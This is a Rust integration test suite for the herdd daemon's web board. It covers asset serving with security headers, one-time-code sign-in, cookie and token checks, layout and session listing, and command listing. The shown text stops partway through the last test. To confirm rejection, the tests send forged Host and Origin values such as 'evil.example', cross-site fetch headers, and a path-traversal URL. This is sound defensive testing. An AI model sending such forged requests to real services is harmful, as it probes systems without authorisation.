//! The board's routes and methods against herdd with stub engines:
//! no herdr, no executor. The stub observer serves a fixed layout and records every pane it
//! is asked to read, so a test sees exactly which panes `pane.peek` would read from herdr.

use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::SocketAddr;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use herd_profile::policy::{compiled_default, DecidedAs, Decision};
use herd_protocol::act::{CheckCaller, Refusal};
use herd_protocol::types::{LayoutPane, LayoutRect, LayoutSplit, LayoutTab, LayoutWorkspace};
use herd_protocol::{BlockedKind, CommandKind, ErrorCode, Level, Ms, Role, SessionStatus};
use herd_store::model::{
    Decided, EventDraft, NewCommand, NewItem, NewPlan, NewSession, Origin, Subject,
};
use herd_testkit::{http_request, HttpResponse, TempHome, WebOwner};
use herdd::{
    ChannelOpener, CheckFuture, Daemon, DaemonConfig, EngineFactory, EngineInput, Engines,
    ExecutorPort, HerdrLayout, HerdrView, LevelFuture, ObserverPort, PeekFuture, Timings,
};
use serde_json::{json, Map, Value};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

// ----------------------------------------------------------------------- stubs

#[derive(Default)]
struct StubObs {
    view: Mutex<Option<HerdrView>>,
    layout: Mutex<Option<HerdrLayout>>,
    since: Mutex<Option<Ms>>,
    reads: Mutex<Vec<String>>,
}

impl ObserverPort for StubObs {
    fn herdr(&self) -> HerdrView {
        self.view.lock().unwrap().unwrap_or(HerdrView::Off)
    }
    fn hint_rebind(&self, _: &str, _: &str) {}
    fn resync(&self) {}
    fn agent_in_pane(&self, _: &str, _: &str) -> bool {
        false
    }
    fn layout(&self) -> Option<HerdrLayout> {
        self.layout.lock().unwrap().clone()
    }
    fn connected_since(&self) -> Option<Ms> {
        *self.since.lock().unwrap()
    }
    fn peek(&self, pane: &str, _lines: u32) -> PeekFuture {
        self.reads.lock().unwrap().push(pane.to_string());
        let text = format!("\u{1b}[1mfirst\u{1b}[0m\nsecond\r\nthird in {pane}\n\n");
        Box::pin(async move { Some(text) })
    }
}

struct StubExec;

impl ExecutorPort for StubExec {
    fn run(&self, _: &str) {}
    fn rescan(&self) {}
    fn check(
        &self,
        _: CommandKind,
        _: Map<String, Value>,
        _: CheckCaller,
        _: Option<String>,
    ) -> CheckFuture {
        Box::pin(async { Err(refusal()) })
    }
    fn check_stored(&self, _: &str) -> CheckFuture {
        Box::pin(async { Err(refusal()) })
    }
    fn level(&self, kind: CommandKind) -> LevelFuture {
        Box::pin(async move {
            Decision {
                as_: DecidedAs::Suggested,
                level: compiled_default(kind),
                trace: json!([]),
                reason: None,
            }
        })
    }
}

fn refusal() -> Refusal {
    Refusal {
        code: ErrorCode::Unavailable,
        reason: "stub".into(),
        message: "the stub executor runs nothing".into(),
        stored: false,
    }
}

struct Stubs(Arc<StubObs>);

impl EngineFactory for Stubs {
    fn start(&self, _: EngineInput) -> Engines {
        Engines {
            observer: self.0.clone(),
            executor: Arc::new(StubExec),
            stop: Box::new(|_| Box::pin(async { Vec::new() })),
        }
    }
}

// ------------------------------------------------------------------------- rig

struct Rig {
    daemon: Option<Daemon>,
    home: TempHome,
    _scratch: tempfile_dir::Dir,
    /// The scratch dir: the artifacts store is `artifacts/root` under it.
    scratch: std::path::PathBuf,
    urls: std::sync::mpsc::Receiver<String>,
    obs: Arc<StubObs>,
    owner: Option<Arc<WebOwner>>,
}

/// The scratch dir's type without naming the tempfile crate.
mod tempfile_dir {
    pub type Dir = Box<dyn std::any::Any + Send>;
}

fn timings() -> Timings {
    Timings {
        sse_keepalive: Duration::from_millis(500),
        profile_scan: Duration::from_millis(150),
        spool_scan: Duration::from_millis(500),
        reconnect_grace: Duration::from_millis(100),
        gone_after_misses: 2,
        shutdown_wait: Duration::from_millis(200),
        herdr_poll_override: Some(Duration::from_millis(100)),
        layout_fresh: Duration::from_secs(60),
        rules_tick: Duration::from_millis(200),
        wake_grace_override: None,
        idle_stuck_override: None,
        supervisor_wait_override: None,
        plan_scan: Duration::from_millis(100),
        note_settle: Duration::from_millis(50),
        utc_offset_override: Some(0),
        backup_first: Duration::from_secs(3600),
        backup_check: Duration::from_secs(3600),
        ledger_scan: Duration::from_millis(200),
        grades_scan: Duration::from_millis(200),
        cleanup_scan: Duration::from_millis(200),
        comment_quiet: Duration::from_millis(1000),
    }
}

/// herdd's config for a test home: stub engines, a channel for the sign-in URLs.
fn config(
    home: &herd_protocol::Home,
    locks: &Path,
    obs: Arc<StubObs>,
) -> (DaemonConfig, std::sync::mpsc::Receiver<String>) {
    let (opener, urls) = ChannelOpener::new();
    let cfg = DaemonConfig {
        home: home.clone(),
        herdr_socket_override: None,
        clock: Arc::new(herd_store::inject::SystemClock),
        entropy: Arc::new(herd_store::inject::OsEntropy),
        opener: Arc::new(opener),
        engines: Arc::new(Stubs(obs)),
        timings: timings(),
        temp_roots: vec![std::env::temp_dir(), "/tmp".into(), "/private/tmp".into()],
        instance_lock_dir: locks.to_path_buf(),
        forge: herdd::ForgeSetup::default(),
        linear: herdd::LinearSetup::default(),
    };
    (cfg, urls)
}

impl Rig {
    async fn start() -> Rig {
        Rig::try_start(0).await.expect("herdd starts")
    }

    /// herdd with `web.port = port` (0: any free port).
    async fn try_start(port: u16) -> Result<Rig, herdd::StartError> {
        let home = herd_testkit::temp_home();
        let scratch = herd_testkit::test_dir();
        let locks = scratch.path().join("locks");
        std::fs::create_dir_all(&locks).unwrap();
        herd_testkit::ProfileBuilder::example()
            .for_tests(&scratch.path().join("no-herdr.sock"), scratch.path())
            .web_port(port)
            .write(&home.home)
            .unwrap();
        let obs = Arc::new(StubObs::default());
        let (cfg, urls) = config(&home.home, &locks, obs.clone());
        let daemon = Daemon::start(cfg).await?;
        let scratch_path = scratch.path().to_path_buf();
        Ok(Rig {
            daemon: Some(daemon),
            home,
            scratch: scratch_path,
            _scratch: Box::new(scratch),
            urls,
            obs,
            owner: None,
        })
    }

    /// herdd stops and starts again on the same home, as a launchd restart or an upgrade
    /// does: the same web port when the profile names one.
    async fn restart(&mut self) {
        self.shutdown().await;
        let (cfg, urls) = config(
            &self.home.home,
            &self.scratch.join("locks"),
            self.obs.clone(),
        );
        self.daemon = Some(Daemon::start(cfg).await.expect("herdd starts again"));
        self.urls = urls;
    }

    fn d(&self) -> &Daemon {
        self.daemon.as_ref().unwrap()
    }

    fn addr(&self) -> SocketAddr {
        self.d().web_addr()
    }

    async fn socket(&self, method: &str, params: Value) -> Value {
        let path = self.d().socket_path().to_path_buf();
        let mut s = tokio::net::UnixStream::connect(path).await.unwrap();
        let req = json!({"id": "t1", "method": method, "params": params});
        s.write_all(format!("{req}\n").as_bytes()).await.unwrap();
        let mut line = String::new();
        BufReader::new(s).read_line(&mut line).await.unwrap();
        serde_json::from_str(&line).unwrap()
    }

    /// A one-time code URL from `web.open`.
    async fn code_url(&self) -> String {
        let v = self.socket("web.open", json!({})).await;
        assert!(v.get("result").is_some(), "{v}");
        self.urls.recv_timeout(Duration::from_secs(5)).unwrap()
    }

    async fn owner(&mut self) -> Arc<WebOwner> {
        if let Some(o) = &self.owner {
            return o.clone();
        }
        let url = self.code_url().await;
        let o = Arc::new(
            blocking(move || WebOwner::from_code_url(&url))
                .await
                .expect("sign in"),
        );
        self.owner = Some(o.clone());
        o
    }

    async fn rpc(&mut self, method: &str, params: Value) -> Value {
        let o = self.owner().await;
        let m = method.to_string();
        blocking(move || o.rpc(&m, params)).await
    }

    async fn ok(&mut self, method: &str, params: Value) -> Value {
        let v = self.rpc(method, params.clone()).await;
        assert!(v.get("result").is_some(), "{method} {params}: {v}");
        v["result"].clone()
    }

    async fn get(&self, path: &str, headers: &[(&str, &str)]) -> HttpResponse {
        let addr = self.addr();
        let path = path.to_string();
        let h: Vec<(String, String)> = headers
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        blocking(move || {
            let h: Vec<(&str, &str)> = h.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
            http_request(addr, "GET", &path, &h, b"").unwrap()
        })
        .await
    }

    fn host(&self) -> String {
        self.addr().to_string()
    }

    async fn write<T: Send + 'static>(
        &self,
        f: impl FnOnce(&mut herd_store::Tx<'_>) -> herd_store::Result<T> + Send + 'static,
    ) -> T {
        self.d().store().write(Origin::herdd(), f).await.unwrap()
    }

    async fn shutdown(&mut self) {
        if let Some(d) = self.daemon.take() {
            d.shutdown().await;
        }
    }
}

async fn blocking<T: Send + 'static>(f: impl FnOnce() -> T + Send + 'static) -> T {
    tokio::task::spawn_blocking(f).await.unwrap()
}

/// A raw request whose answer has no body to wait for (`HEAD`): the status line, the headers
/// and whatever followed them.
fn raw(addr: SocketAddr, req: &str) -> (u16, Vec<(String, String)>, Vec<u8>) {
    let mut s = std::net::TcpStream::connect(addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    s.write_all(req.as_bytes()).unwrap();
    let mut all = Vec::new();
    s.read_to_end(&mut all).unwrap();
    let end = all.windows(4).position(|w| w == b"\r\n\r\n").unwrap();
    let head = String::from_utf8_lossy(&all[..end]).to_string();
    let mut lines = head.lines();
    let status = lines
        .next()
        .unwrap()
        .split(' ')
        .nth(1)
        .unwrap()
        .parse()
        .unwrap();
    let headers = lines
        .filter_map(|l| l.split_once(':'))
        .map(|(k, v)| (k.trim().to_ascii_lowercase(), v.trim().to_string()))
        .collect();
    (status, headers, all[end + 4..].to_vec())
}

fn now_ms() -> Ms {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis() as Ms
}

fn command_id() -> String {
    static N: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);
    let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let mut r = [0u8; 10];
    r[2..].copy_from_slice(&n.to_be_bytes());
    herd_protocol::ids::new_command_id(now_ms(), r)
}

fn assert_app_headers(r: &HttpResponse) {
    let csp = r.header("content-security-policy").expect("CSP");
    for d in [
        "default-src 'self'",
        "script-src 'self'",
        "style-src 'self'",
        "object-src 'none'",
        "base-uri 'none'",
        "frame-ancestors 'none'",
        "form-action 'none'",
        "require-trusted-types-for 'script'",
        "trusted-types 'none'",
    ] {
        assert!(csp.contains(d), "{d}: {csp}");
    }
    assert_eq!(
        r.header("cross-origin-resource-policy"),
        Some("same-origin")
    );
    assert_eq!(r.header("x-content-type-options"), Some("nosniff"));
}

// ----------------------------------------------------------------------- tests

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g1_the_app_files_are_served_from_the_table_with_type_etag_and_csp() {
    let mut r = Rig::start().await;
    let host = r.host();
    let h = [("Host", host.as_str())];
    for (path, mime) in [
        ("/", "text/html; charset=utf-8"),
        ("/v2.css", "text/css; charset=utf-8"),
        ("/v2.js", "text/javascript; charset=utf-8"),
        ("/v2-geist.woff2", "font/woff2"),
    ] {
        let resp = r.get(path, &h).await;
        assert_eq!(resp.status, 200, "{path}");
        assert_eq!(resp.header("content-type"), Some(mime), "{path}");
        assert_eq!(resp.header("cache-control"), Some("no-cache"), "{path}");
        assert_app_headers(&resp);
        let i = herdd::web::find(path).unwrap();
        assert_eq!(resp.body, herdd::web::ASSETS[i].bytes, "{path}");
        let tag = resp.header("etag").unwrap().to_string();
        assert_eq!(tag, herdd::web::etag(i));
        // The same ETag again: 304, no body.
        let again = r
            .get(path, &[("Host", &host), ("If-None-Match", &tag)])
            .await;
        assert_eq!(again.status, 304, "{path}");
        assert!(again.body.is_empty());
        assert_eq!(again.header("etag"), Some(tag.as_str()));
        let other = r
            .get(path, &[("Host", &host), ("If-None-Match", "\"stale\"")])
            .await;
        assert_eq!(other.status, 200, "{path}");
    }
    // HEAD: the headers of a GET, no body.
    let addr = r.addr();
    let req = format!("HEAD /v2.css HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n");
    let (status, headers, body) = blocking(move || raw(addr, &req)).await;
    assert_eq!(status, 200);
    let len = herdd::web::ASSETS[herdd::web::find("/v2.css").unwrap()]
        .bytes
        .len();
    assert!(
        headers.contains(&("content-length".into(), len.to_string())),
        "{headers:?}"
    );
    assert!(body.is_empty());
    // Host: `localhost` is the content host: with no store in use it sends the
    // app's paths to 127.0.0.1, sandboxed, and serves none of them; any other Host is refused.
    let port = addr.port();
    let local = format!("localhost:{port}");
    let resp = r.get("/v2.js", &[("Host", &local)]).await;
    assert_eq!(resp.status, 308);
    assert_eq!(
        resp.header("location"),
        Some(format!("http://127.0.0.1:{port}/v2.js").as_str())
    );
    assert!(resp
        .header("content-security-policy")
        .unwrap()
        .starts_with("sandbox;"));
    assert!(resp.body.is_empty());
    for bad in ["evil.example", "127.0.0.1:1", "localhost:1"] {
        let resp = r.get("/", &[("Host", bad)]).await;
        assert_eq!(resp.status, 403, "{bad}");
        assert_app_headers(&resp);
    }
    assert_eq!(r.get("/", &[]).await.status, 403, "no Host");
    // Only the table is served.
    for path in [
        "/index.html",
        "/v2.html",
        "/v2.js/",
        "/web/v2.js",
        "/x/../v2.js",
    ] {
        assert_eq!(r.get(path, &h).await.status, 404, "{path}");
    }
    let resp =
        blocking(move || http_request(addr, "POST", "/", &[("Host", &host)], b"x").unwrap()).await;
    assert_eq!(resp.status, 405);
    assert_eq!(resp.header("allow"), Some("GET, HEAD"));
    // The files carry no token, signed in or not.
    let o = r.owner().await;
    for a in herdd::web::ASSETS {
        let text = String::from_utf8_lossy(a.bytes);
        assert!(!text.contains(o.write_token()), "{}", a.path);
    }
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g1_board_v2_is_served_at_root_auth_and_v2_and_nothing_at_v1() {
    let mut r = Rig::start().await;
    let host = r.host();
    let h = [("Host", host.as_str())];
    let v2 = include_bytes!("../web/v2.html").as_slice();
    // Every header but the ETag, which names the file.
    let same = |resp: &HttpResponse| -> Vec<(String, String)> {
        let mut hs: Vec<(String, String)> = resp
            .headers
            .iter()
            .filter(|(k, _)| !["etag", "date", "content-length"].contains(&k.as_str()))
            .cloned()
            .collect();
        hs.sort();
        hs
    };
    let mut first: Option<Vec<(String, String)>> = None;
    for (path, page) in [("/", v2), ("/auth", v2), ("/v2", v2)] {
        let resp = r.get(path, &h).await;
        assert_eq!(resp.status, 200, "{path}");
        assert_eq!(resp.body, page, "{path}");
        assert_eq!(
            resp.header("content-type"),
            Some("text/html; charset=utf-8"),
            "{path}"
        );
        assert_eq!(
            resp.header("referrer-policy"),
            Some("no-referrer"),
            "{path}"
        );
        assert_app_headers(&resp);
        let hs = same(&resp);
        match &first {
            None => first = Some(hs),
            Some(f) => assert_eq!(&hs, f, "{path} has other headers than /"),
        }
    }
    // The old board is gone: its page and its files are not served.
    for path in ["/v1", "/app.js", "/app.css", "/api.js", "/floor.js"] {
        assert_eq!(r.get(path, &h).await.status, 404, "{path}");
    }
    r.shutdown().await;
}

/// One refused sign-in: what it shows, its headers, its body and the status it gets.
type Case<'a> = (&'a str, Vec<(&'a str, &'a str)>, &'a str, u16);

/// `POST /api/session` with these headers and body.
async fn post_session(r: &Rig, headers: &[(&str, &str)], body: &str) -> HttpResponse {
    let addr = r.addr();
    let h: Vec<(String, String)> = headers
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
    let body = body.to_string();
    blocking(move || {
        let h: Vec<(&str, &str)> = h.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
        http_request(addr, "POST", "/api/session", &h, body.as_bytes()).unwrap()
    })
    .await
}

/// An answer that refuses and hands out nothing: an `unauthorized` error, no token, no cookie.
fn refused_without_token(resp: &HttpResponse, status: u16, what: &str) {
    assert_eq!(resp.status, status, "{what}: {resp:?}");
    assert_eq!(
        resp.json().unwrap()["error"]["code"],
        "unauthorized",
        "{what}: {resp:?}"
    );
    assert!(
        !String::from_utf8_lossy(&resp.body).contains("write_token"),
        "{what}: {resp:?}"
    );
    assert!(resp.header("set-cookie").is_none(), "{what}: {resp:?}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g2_g3_only_the_one_time_code_buys_the_cookie_and_the_token() {
    let mut r = Rig::start().await;
    let host = r.host();
    let origin = format!("http://{host}");
    let url = r.code_url().await;
    // The code rides in the fragment, which a browser never sends to a server.
    let code = url
        .strip_prefix(&format!("http://{host}/auth#code="))
        .unwrap_or_else(|| panic!("{url}"))
        .to_string();
    assert_eq!(code.len(), 32, "{url}");
    // /auth is the app's page; a GET of it, even with the code in a query, changes nothing.
    for path in ["/auth".to_string(), format!("/auth?code={code}")] {
        let page = r.get(&path, &[("Host", &host)]).await;
        assert_eq!(page.status, 200, "{path}");
        assert_eq!(
            page.header("content-type"),
            Some("text/html; charset=utf-8")
        );
        assert!(page.header("set-cookie").is_none(), "{path}");
        assert_eq!(page.body, herdd::web::ASSETS[0].bytes, "{path}");
        assert_app_headers(&page);
    }
    let good = format!(r#"{{"code":"{code}"}}"#);
    let base = [
        ("Host", host.as_str()),
        ("Origin", origin.as_str()),
        ("Content-Type", "application/json"),
    ];
    // Every refusal leaves the code unspent.
    let with = |extra: &[(&'static str, &'static str)]| {
        let mut h: Vec<(&str, &str)> = base.to_vec();
        h.extend_from_slice(extra);
        h
    };
    let cases: Vec<Case> = vec![
        (
            "wrong Host",
            vec![
                ("Host", "evil.example"),
                ("Origin", origin.as_str()),
                ("Content-Type", "application/json"),
            ],
            good.as_str(),
            403,
        ),
        (
            "no Origin",
            vec![
                ("Host", host.as_str()),
                ("Content-Type", "application/json"),
            ],
            good.as_str(),
            403,
        ),
        (
            "wrong Origin",
            vec![
                ("Host", host.as_str()),
                ("Origin", "http://127.0.0.1:1"),
                ("Content-Type", "application/json"),
            ],
            good.as_str(),
            403,
        ),
        (
            "two Origins",
            with(&[("Origin", "http://evil.example")]),
            good.as_str(),
            403,
        ),
        (
            "the right Origin twice",
            {
                let mut h = base.to_vec();
                h.push(("Origin", origin.as_str()));
                h
            },
            good.as_str(),
            403,
        ),
        (
            "Sec-Fetch-Site cross-site",
            with(&[("Sec-Fetch-Site", "cross-site")]),
            good.as_str(),
            403,
        ),
        (
            "Sec-Fetch-Site twice",
            with(&[
                ("Sec-Fetch-Site", "cross-site"),
                ("Sec-Fetch-Site", "cross-site"),
            ]),
            good.as_str(),
            403,
        ),
        (
            "Sec-Fetch-Site same-origin twice",
            with(&[
                ("Sec-Fetch-Site", "same-origin"),
                ("Sec-Fetch-Site", "same-origin"),
            ]),
            good.as_str(),
            403,
        ),
        (
            "not JSON",
            vec![
                ("Host", host.as_str()),
                ("Origin", origin.as_str()),
                ("Content-Type", "text/plain"),
            ],
            good.as_str(),
            401,
        ),
        ("no code", base.to_vec(), "{}", 401),
        ("a wrong code", base.to_vec(), r#"{"code":"00"}"#, 401),
    ];
    for (what, h, body, status) in &cases {
        let resp = post_session(&r, h, body).await;
        refused_without_token(&resp, *status, what);
    }
    // The page's own request: 200, the cookie and the token.
    let resp = post_session(&r, &with(&[("Sec-Fetch-Site", "same-origin")]), &good).await;
    assert_eq!(resp.status, 200, "{resp:?}");
    assert_eq!(resp.header("cache-control"), Some("no-store"));
    assert_eq!(resp.header("referrer-policy"), Some("no-referrer"));
    assert_eq!(resp.header("content-type"), Some("application/json"));
    assert!(resp.header("content-security-policy").is_some(), "W1");
    let set = resp.header("set-cookie").unwrap().to_string();
    for flag in ["HttpOnly", "SameSite=Strict", "Path=/"] {
        assert!(set.contains(flag), "{flag}: {set}");
    }
    let cookie = set.split(';').next().unwrap().to_string();
    assert!(cookie.starts_with("herd_"), "{cookie}");
    let v = resp.json().unwrap();
    let token = v["write_token"].as_str().unwrap().to_string();
    assert_eq!(token.len(), 64);
    assert_eq!(v["profile"], "example");
    assert_eq!(v["machine"].as_str().unwrap().len(), 8);
    assert!(herd_protocol::parse_ms(v["expires_at"].as_str().unwrap()).unwrap() > now_ms());
    // The code is single use.
    let again = post_session(&r, &base, &good).await;
    refused_without_token(&again, 401, "a used code");

    // W4: the cookie alone never buys the token. A client outside a browser sends no
    // Sec-Fetch-Site and no Origin; it gets nothing on either method.
    let resp = r
        .get("/api/session", &[("Host", &host), ("Cookie", &cookie)])
        .await;
    refused_without_token(&resp, 405, "GET with a valid cookie");
    assert_eq!(resp.header("allow"), Some("POST"));
    let resp = r
        .get(
            "/api/session",
            &[
                ("Host", &host),
                ("Cookie", &cookie),
                ("Origin", &origin),
                ("Sec-Fetch-Site", "same-origin"),
            ],
        )
        .await;
    refused_without_token(&resp, 405, "GET with a cookie and browser headers");
    let resp = post_session(&r, &[("Host", &host), ("Cookie", &cookie)], "").await;
    refused_without_token(&resp, 403, "POST with only a valid cookie");
    let resp = post_session(
        &r,
        &[
            ("Host", &host),
            ("Cookie", &cookie),
            ("Origin", &origin),
            ("Content-Type", "application/json"),
        ],
        "{}",
    )
    .await;
    refused_without_token(&resp, 401, "POST with a cookie and no code");

    // That token is the one /api/rpc takes, with that cookie, and only with it.
    let addr = r.addr();
    let rpc = |cookie: String, token: String| {
        let (h2, o2) = (host.clone(), origin.clone());
        blocking(move || {
            http_request(
                addr,
                "POST",
                "/api/rpc",
                &[
                    ("Host", &h2),
                    ("Origin", &o2),
                    ("Cookie", &cookie),
                    ("Content-Type", "application/json"),
                    ("X-Herd-Token", &token),
                ],
                br#"{"id":"1","method":"hello","params":{}}"#,
            )
            .unwrap()
        })
    };
    let resp = rpc(cookie.clone(), token.clone()).await;
    assert_eq!(
        resp.json().unwrap()["result"]["protocol"],
        "herd",
        "{resp:?}"
    );
    // The testkit signs in the same way, with a session of its own.
    let o = r.owner().await;
    assert_eq!(o.write_token().len(), 64);
    assert_ne!(o.write_token(), token);
    assert!(r.ok("hello", json!({})).await["api"].is_number());
    let resp = rpc(cookie, o.write_token().to_string()).await;
    assert_eq!(resp.status, 401, "another session's token: {resp:?}");
    r.shutdown().await;
}

fn layout(panes: &[(&str, Option<&str>)]) -> HerdrLayout {
    HerdrLayout {
        at: now_ms(),
        workspaces: vec![LayoutWorkspace {
            id: "w1".into(),
            label: "Main".into(),
            tabs: vec![LayoutTab {
                id: "w1:t1".into(),
                label: "agents".into(),
                area: LayoutRect {
                    x: 0,
                    y: 0,
                    w: 200,
                    h: 50,
                },
                zoomed: false,
                splits: Vec::new(),
                panes: panes
                    .iter()
                    .enumerate()
                    .map(|(i, (p, agent))| LayoutPane {
                        pane: p.to_string(),
                        x: i as u32 * 50,
                        y: 0,
                        w: 50,
                        h: 50,
                        focused: i == 0,
                        session: None,
                        agent: agent.map(str::to_string),
                        label: None,
                    })
                    .collect(),
            }],
        }],
    }
}

/// A session row bound to `pane`; `role` None makes it unmanaged.
async fn bound(
    r: &Rig,
    role: Option<Role>,
    pane: &str,
    restored: bool,
    edit: impl FnOnce(&mut NewSession) + Send + 'static,
) -> String {
    let (pane, terminal) = (pane.to_string(), format!("term-{pane}"));
    // Rows made in one millisecond would list in id order; the tests read them by age.
    tokio::time::sleep(Duration::from_millis(3)).await;
    r.write(move |tx| {
        let mut s = NewSession::new("claude", role);
        s.name = Some(format!("agent-{pane}"));
        edit(&mut s);
        let s = tx.create_session(s)?;
        tx.bind_session(&s.id, &terminal, &pane, restored)?;
        Ok(s.id)
    })
    .await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g4_g6_layout_and_sessions_show_every_fact_without_working_directories() {
    let mut r = Rig::start().await;
    // herdr off: an empty layout that says so.
    let v = r.ok("layout.get", json!({})).await;
    assert_eq!(v, json!({"herdr": "off", "at": null, "workspaces": []}));
    // A planner herd started (blocked, with a model and a harness id), an agent herd does
    // not manage, a restored row, and one that exited.
    let planner = bound(&r, Some(Role::Planner), "w1:p1", false, |s| {
        s.harness_session_id = Some("0b5c1234-0000-4000-8000-000000000000".into());
        s.model = Some("opus".into());
        s.cwd = Some("/home/secret/project".into());
    })
    .await;
    let p2 = planner.clone();
    r.write(move |tx| {
        tx.set_session_status(
            &p2,
            SessionStatus::Blocked,
            Some(BlockedKind::Question),
            Some("<b>Pick</b> one"),
        )
    })
    .await;
    let foreign = bound(&r, None, "w1:p2", false, |_| {}).await;
    // The owner wrote to their agent: a turn started, then ended.
    let f2 = foreign.clone();
    let before = now_ms();
    r.write(move |tx| {
        tx.set_session_status(&f2, SessionStatus::Idle, None, None)?;
        tx.set_session_status(&f2, SessionStatus::Working, None, None)?;
        tx.set_session_status(&f2, SessionStatus::Idle, None, None)
    })
    .await;
    let restored = bound(&r, Some(Role::Worker), "w1:p3", true, |_| {}).await;
    let gone = bound(&r, Some(Role::Worker), "w1:p9", false, |_| {}).await;
    let g2 = gone.clone();
    r.write(move |tx| tx.end_session(&g2, herd_store::model::SessionEnd::Exited, "test"))
        .await;
    *r.obs.view.lock().unwrap() = Some(HerdrView::Connected { readonly: false });
    let mut l = layout(&[
        ("w1:p1", Some("claude")),
        ("w1:p2", Some("pi")),
        ("w1:p3", Some("claude")),
        ("w1:p4", None),
    ]);
    // The owner named the pane of their own agent in herdr.
    l.workspaces[0].tabs[0].panes[1].label = Some("my notes".into());
    // The tab's splits as herdr reports them, and its zoom (board v2's Map draws them).
    l.workspaces[0].tabs[0].zoomed = true;
    l.workspaces[0].tabs[0].splits = vec![LayoutSplit {
        direction: "right".into(),
        ratio: 0.25,
        x: 0,
        y: 0,
        w: 200,
        h: 50,
    }];
    *r.obs.layout.lock().unwrap() = Some(l);

    let v = r.ok("layout.get", json!({})).await;
    assert_eq!(v["herdr"], "connected");
    assert!(v["at"].is_string(), "{v}");
    let panes = &v["workspaces"][0]["tabs"][0]["panes"];
    assert_eq!(v["workspaces"][0]["label"], "Main");
    assert_eq!(
        v["workspaces"][0]["tabs"][0]["area"],
        json!({"x":0,"y":0,"w":200,"h":50})
    );
    assert_eq!(v["workspaces"][0]["tabs"][0]["zoomed"], true);
    assert_eq!(
        v["workspaces"][0]["tabs"][0]["splits"],
        json!([{"direction":"right","ratio":0.25,"x":0,"y":0,"w":200,"h":50}])
    );
    assert_eq!(
        panes[0],
        json!({"pane":"w1:p1","x":0,"y":0,"w":50,"h":50,"focused":true,"session":planner,"agent":"claude","label":null})
    );
    assert_eq!(panes[1]["session"], foreign.as_str());
    assert_eq!(panes[1]["agent"], "pi");
    assert_eq!(panes[1]["label"], "my notes");
    assert_eq!(panes[2]["session"], restored.as_str());
    assert_eq!(panes[3]["session"], Value::Null, "a shell");
    assert_eq!(panes[3]["agent"], Value::Null);
    assert!(
        !v.to_string().contains("secret"),
        "no working directory: {v}"
    );
    // The socket does not serve the owner's layout.
    let s = r.socket("layout.get", json!({})).await;
    assert_eq!(s["error"]["code"], "bad_request", "{s}");

    let v = r.ok("sessions.list", json!({})).await;
    let rows = v["sessions"].as_array().unwrap();
    let ids: Vec<&str> = rows.iter().map(|s| s["id"].as_str().unwrap()).collect();
    assert_eq!(
        ids,
        vec![planner.as_str(), foreign.as_str(), restored.as_str()],
        "starting and live only"
    );
    let p = &rows[0];
    assert_eq!(p["role"], "planner");
    assert_eq!(p["status"], "blocked");
    assert_eq!(p["blocked_kind"], "question");
    assert_eq!(
        p["blocked_text"], "<b>Pick</b> one",
        "stored as sent, the page shows it as text"
    );
    assert_eq!(p["model"], "opus");
    assert_eq!(p["where"], "Main › agents");
    assert_eq!(
        p["resume"],
        json!(["claude", "--resume", "0b5c1234-0000-4000-8000-000000000000"])
    );
    assert!(herd_protocol::parse_ms(p["created_at"].as_str().unwrap()).is_ok());
    assert!(herd_protocol::parse_ms(p["status_at"].as_str().unwrap()).is_ok());
    assert!(p.get("restored").is_none(), "{p}");
    assert!(!v.to_string().contains("/home/secret"), "{v}");
    assert_eq!(rows[1]["role"], Value::Null);
    // When each session last started a turn: the owner's agent's turn; none for the
    // planner, which never worked.
    let turn = herd_protocol::parse_ms(rows[1]["last_turn_at"].as_str().unwrap()).unwrap();
    assert!(turn >= before && turn <= now_ms(), "{}", rows[1]);
    assert!(p.get("last_turn_at").is_none(), "{p}");
    assert!(
        rows[1].get("restored").is_none(),
        "an unmanaged row is never restored"
    );
    assert_eq!(rows[2]["restored"], true, "{}", rows[2]);
    let v = r.ok("sessions.list", json!({"states": ["exited"]})).await;
    assert_eq!(v["sessions"][0]["id"], gone.as_str());
    assert_eq!(v["sessions"].as_array().unwrap().len(), 1);
    for bad in [json!({"states": ["sleeping"]}), json!({"state": ["live"]})] {
        let e = r.rpc("sessions.list", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    // The socket serves sessions.list too (no screens, no layout).
    assert!(r
        .socket("sessions.list", json!({}))
        .await
        .get("result")
        .is_some());
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g7_g8_commands_newest_first_with_filters_and_plans_on_the_board() {
    let mut r = Rig::start().await;
    let s1 = bound(&r, Some(Role::Worker), "w1:p1", false, |_| {}).await;
    let mut made = Vec::new();
    for (kind, session) in [
        (CommandKind::SessionClose, Some(s1.clone())),
        (CommandKind::SessionStart, None),
        (CommandKind::SessionClose, None),
    ] {
        tokio::time::sleep(Duration::from_millis(3)).await;
        let id = command_id();
        made.push(id.clone());
        let mut subject = Subject::none();
        subject.session = session;
        r.write(move |tx| {
            tx.submit_command(
                NewCommand::new(id, kind, Decided::Suggested)
                    .subject(subject)
                    .level(Level::Click)
                    .expires_at(now_ms() + 600_000)
                    .reason("test"),
            )
            .map(drop)
        })
        .await;
    }
    let v = r.ok("cmd.list", json!({})).await;
    let ids: Vec<String> = v["commands"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["id"].as_str().unwrap().to_string())
        .collect();
    assert_eq!(
        ids[..3],
        [made[2].clone(), made[1].clone(), made[0].clone()],
        "newest first"
    );
    assert!(ids.len() >= 4, "and herdd's first ack: {ids:?}");
